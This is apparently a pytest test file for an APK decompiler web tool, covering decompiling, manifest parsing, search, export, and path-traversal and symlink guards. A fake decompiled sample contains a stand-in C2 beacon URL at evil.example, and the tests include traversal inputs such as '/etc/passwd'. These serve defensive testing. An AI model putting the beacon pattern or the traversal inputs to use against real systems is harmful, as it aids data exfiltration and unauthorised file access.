"""Tests for the APK Decompiler. jadx is faked except in the optional real-engine test."""

import io
import os
import re
import subprocess
import zipfile

import pytest

MANIFEST = ('<?xml version="1.0" encoding="utf-8"?>\n<manifest xmlns:android="http://schemas.android.com/apk/res/android"'
            ' android:versionName="3.1" package="com.demo.app">\n'
            '    <uses-sdk android:minSdkVersion="24" android:targetSdkVersion="34"/>\n'
            '    <uses-permission android:name="android.permission.INTERNET"/>\n'
            '    <uses-permission android:name="android.permission.READ_SMS"/>\n'
            '    <application><activity android:name=".Main"/><service android:name=".Sync"/></application>\n'
            '</manifest>\n')
MAIN = ('package com.demo.app;\n\npublic class Main {\n    static final String C2 = "https://evil.example/gate.php";\n'
        '    void run() {\n        send(C2);\n    }\n}\n')


def _apk_bytes():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w') as z:
        z.writestr('AndroidManifest.xml', b'\x03\x00\x08\x00')
        z.writestr('classes.dex', b'dex\n035\x00')
    return buf.getvalue()


@pytest.fixture
def dc(tmp_path, monkeypatch):
    from tools import apk_decompile

    monkeypatch.setattr(apk_decompile, 'WORK_DIR', str(tmp_path / 'dc'))
    return apk_decompile


@pytest.fixture
def fake_jadx(dc, monkeypatch, tmp_path):
    calls = []

    def run(cmd, **kwargs):
        calls.append(cmd)
        if '--version' in cmd:
            return subprocess.CompletedProcess(cmd, 0, stdout='1.5.7\n', stderr='')
        if 'jadx.cli.JadxCLI' not in cmd:
            return subprocess.CompletedProcess(cmd, 0, stdout='0.0.0', stderr='')
        out = cmd[cmd.index('-d') + 1]
        files = {'resources/AndroidManifest.xml': MANIFEST, 'sources/com/demo/app/Main.java': MAIN,
                 'sources/com/demo/app/a.java': 'package com.demo.app;\nclass a {}\n',
                 'resources/res/values/strings.xml': '<resources><string name="c2">evil.example</string></resources>\n'}
        for rel, text in files.items():
            os.makedirs(os.path.dirname(os.path.join(out, rel)), exist_ok=True)
            with open(os.path.join(out, rel), 'w') as fh:
                fh.write(text)
        with open(os.path.join(out, 'resources', 'icon.png'), 'wb') as fh:
            fh.write(b'\x89PNG\r\n\x1a\n\0\0\0')
        return subprocess.CompletedProcess(cmd, 3, stdout='', stderr=(
            'ERROR - Method generation error in com.demo.app.a.b()\nERROR - finished with errors, count: 2\n'))

    java = tmp_path / 'java'
    java.write_text('#!/bin/sh\n')
    java.chmod(0o755)
    jar = tmp_path / 'jadx.jar'
    jar.write_bytes(b'PK')
    monkeypatch.setenv('MOTOKU_JAVA_PATH', str(java))
    monkeypatch.setenv('MOTOKU_JADX_JAR', str(jar))
    dc._version.cache_clear()
    from tools import apk_convert
    apk_convert._apkeditor_version.cache_clear()
    monkeypatch.setattr(dc.subprocess, 'run', run)
    yield calls
    dc._version.cache_clear()
    apk_convert._apkeditor_version.cache_clear()


def _decompiled(dc, tmp_path, deobf=False):
    sample = tmp_path / 'demo.apk'
    sample.write_bytes(_apk_bytes())
    decompile_id, name = dc.import_file(str(sample), 'demo.apk')
    return decompile_id, dc.decompile(decompile_id, name, deobf)


def test_decompile_summarises_output_and_deletes_sample(dc, fake_jadx, tmp_path):
    decompile_id, result = _decompiled(dc, tmp_path, deobf=True)
    cmd = next(c for c in fake_jadx if 'jadx.cli.JadxCLI' in c and '-d' in c)
    assert '--deobf' in cmd and '--show-bad-code' in cmd and cmd[1] == '-Xmx2g'
    assert result['source_files'] == 2 and result['resource_files'] == 3 and result['errors'] == 2
    m = result['manifest']
    assert (m['package'], m['version_name'], m['min_sdk'], m['permissions'], m['activities'], m['services']) == \
        ('com.demo.app', '3.1', '24', 2, 1, 1)
    assert result['packages'] == [('com.demo', 2)]
    assert os.listdir(os.path.join(dc.WORK_DIR, decompile_id, 'in')) == []


def test_decompile_failure_without_output(dc, fake_jadx, tmp_path, monkeypatch):
    monkeypatch.setattr(dc.subprocess, 'run', lambda cmd, **kw: subprocess.CompletedProcess(
        cmd, 1, stdout='', stderr='ERROR - jadx error: Unknown input file format\n'))
    sample = tmp_path / 'x.apk'
    sample.write_bytes(_apk_bytes())
    decompile_id, name = dc.import_file(str(sample), 'x.apk')
    with pytest.raises(RuntimeError, match='Unknown input file format'):
        dc.decompile(decompile_id, name)


def test_browse_read_search_and_export(dc, fake_jadx, tmp_path):
    decompile_id, _ = _decompiled(dc, tmp_path)
    top = dc.list_dir(decompile_id, '')
    assert [e['name'] for e in top['entries']] == ['resources', 'sources'] and top['entries'][0]['dir']
    listing = dc.list_dir(decompile_id, 'resources')
    assert [e['name'] for e in listing['entries']] == ['res', 'AndroidManifest.xml', 'icon.png']  # dirs first

    java = dc.read_file(decompile_id, 'sources/com/demo/app/Main.java')
    assert java['language'] == 'java' and 'evil.example' in java['content'] and not java['binary']
    assert dc.read_file(decompile_id, 'resources/icon.png')['binary'] is True

    hits = dc.search(decompile_id, 'EVIL.example')
    assert {h['path'] for h in hits['hits']} == {'sources/com/demo/app/Main.java', 'resources/res/values/strings.xml'}
    assert next(h for h in hits['hits'] if h['path'].endswith('Main.java'))['line'] == 4
    assert dc.search(decompile_id, 'evil.example', 'resources')['hits'][0]['path'].startswith('resources/')
    with pytest.raises(ValueError, match='minimal'):
        dc.search(decompile_id, 'ab')

    with zipfile.ZipFile(dc.export_zip(decompile_id)) as z:
        assert 'sources/com/demo/app/Main.java' in z.namelist()


@pytest.mark.parametrize('rel', ['../in', '../../x', 'sources/../../../../etc', 'sources/../../export.zip'])
def test_paths_cannot_escape_output(dc, fake_jadx, tmp_path, rel):
    decompile_id, _ = _decompiled(dc, tmp_path)
    with pytest.raises(ValueError):
        dc.resolve(decompile_id, rel)


def test_absolute_paths_stay_inside_output(dc, fake_jadx, tmp_path):
    decompile_id, _ = _decompiled(dc, tmp_path)
    assert dc.resolve(decompile_id, '/etc/passwd').startswith(os.path.realpath(dc.WORK_DIR))
    with pytest.raises(FileNotFoundError):
        dc.read_file(decompile_id, '/etc/passwd')


def test_symlinks_are_not_followed(dc, fake_jadx, tmp_path):
    decompile_id, _ = _decompiled(dc, tmp_path)
    out = os.path.join(dc.WORK_DIR, decompile_id, 'out')
    os.symlink('/etc/hostname', os.path.join(out, 'sources', 'leak.txt'))
    assert 'leak.txt' not in [e['name'] for e in dc.list_dir(decompile_id, 'sources')['entries']]
    with pytest.raises(ValueError):
        dc.read_file(decompile_id, 'sources/leak.txt')


def test_import_validation(dc, tmp_path):
    for name, data, msg in [('x.txt', b'PK\x03\x04', 'Hanya file'), ('x.apk', b'MZ\x90\x00', 'bukan APK')]:
        path = tmp_path / 'f'
        path.write_bytes(data)
        with pytest.raises(ValueError, match=msg):
            dc.import_file(str(path), name)


@pytest.mark.skipif(not os.environ.get('MOTOKU_TEST_APK'), reason='set MOTOKU_TEST_APK to a real .apk')
def test_real_jadx(dc, tmp_path):
    if not dc.engine_status()['available']:
        pytest.skip('jadx/Java tidak terpasang')
    decompile_id, name = dc.import_file(os.environ['MOTOKU_TEST_APK'], 'real.apk')
    result = dc.decompile(decompile_id, name)
    assert result['source_files'] > 0 and result['manifest'].get('package')
    assert '<manifest' in dc.read_file(decompile_id, 'resources/AndroidManifest.xml')['content']


# ── routes ──

def test_decompiler_routes(client, dc, fake_jadx, tmp_path):
    resp = client.post('/apk-decompiler', data={'sample': (io.BytesIO(_apk_bytes()), 'demo.apk'), 'deobf': '1'},
                       content_type='multipart/form-data')
    assert resp.status_code == 302
    page = client.get(resp.headers['Location']).get_data(as_text=True)
    assert 'com.demo.app' in page and 'data-open="resources/AndroidManifest.xml"' in page and 'deobfuscated' in page
    base = re.search(r'data-base="([^"]+)"', page).group(1)

    tree = client.get(f'{base}/tree?path=sources').get_json()
    assert tree['entries'][0]['name'] == 'com'
    got = client.get(f'{base}/file?path=sources/com/demo/app/Main.java').get_json()
    assert got['language'] == 'java'
    assert client.get(f'{base}/file?path=../in').status_code == 400
    assert client.get(f'{base}/file?path=nope.java').status_code == 404
    assert client.get(f'{base}/search?q=gate.php').get_json()['hits'][0]['line'] == 4
    raw = client.get(f'{base}/raw?path=sources/com/demo/app/Main.java')
    assert raw.status_code == 200 and raw.mimetype == 'application/octet-stream'
    assert raw.headers['X-Content-Type-Options'] == 'nosniff'
    assert client.get(f'{base}/export.zip').mimetype == 'application/zip'
    assert client.get('/apk-decompiler/not-an-id/tree').status_code == 400


def test_decompiler_route_errors_and_import(client, dc, fake_jadx, tmp_path, monkeypatch):
    from tools import apk_download

    resp = client.post('/apk-decompiler', data={'sample': (io.BytesIO(b'hello'), 'a.apk')},
                       content_type='multipart/form-data')
    assert resp.status_code == 400 and 'bukan APK' in resp.get_data(as_text=True)

    monkeypatch.setattr(apk_download, 'WORK_DIR', str(tmp_path / 'dl'))
    download_id = apk_download.new_download_id()
    with open(os.path.join(apk_download.WORK_DIR, download_id, 'out', 'app.apk'), 'wb') as fh:
        fh.write(_apk_bytes())
    resp = client.post('/apk-decompiler/import', data={'source': 'download', 'id': download_id, 'file': 'app.apk'})
    assert resp.status_code == 302 and 'job=' in resp.headers['Location']
    assert client.post('/apk-decompiler/import', data={'source': 'download', 'id': download_id,
                                                        'file': '../x'}).status_code == 404
    assert client.post('/apk-decompiler/import', data={'source': 'evil', 'id': download_id}).status_code == 400

    monkeypatch.setenv('MOTOKU_JADX_JAR', str(tmp_path / 'missing.jar'))
    monkeypatch.setattr(dc, 'jadx_jar', lambda: None)
    resp = client.post('/apk-decompiler', data={'sample': (io.BytesIO(_apk_bytes()), 'a.apk')},
                       content_type='multipart/form-data')
    assert resp.status_code == 503 and 'jadx' in resp.get_data(as_text=True)
    assert b'APK Decompiler' in client.get('/').data
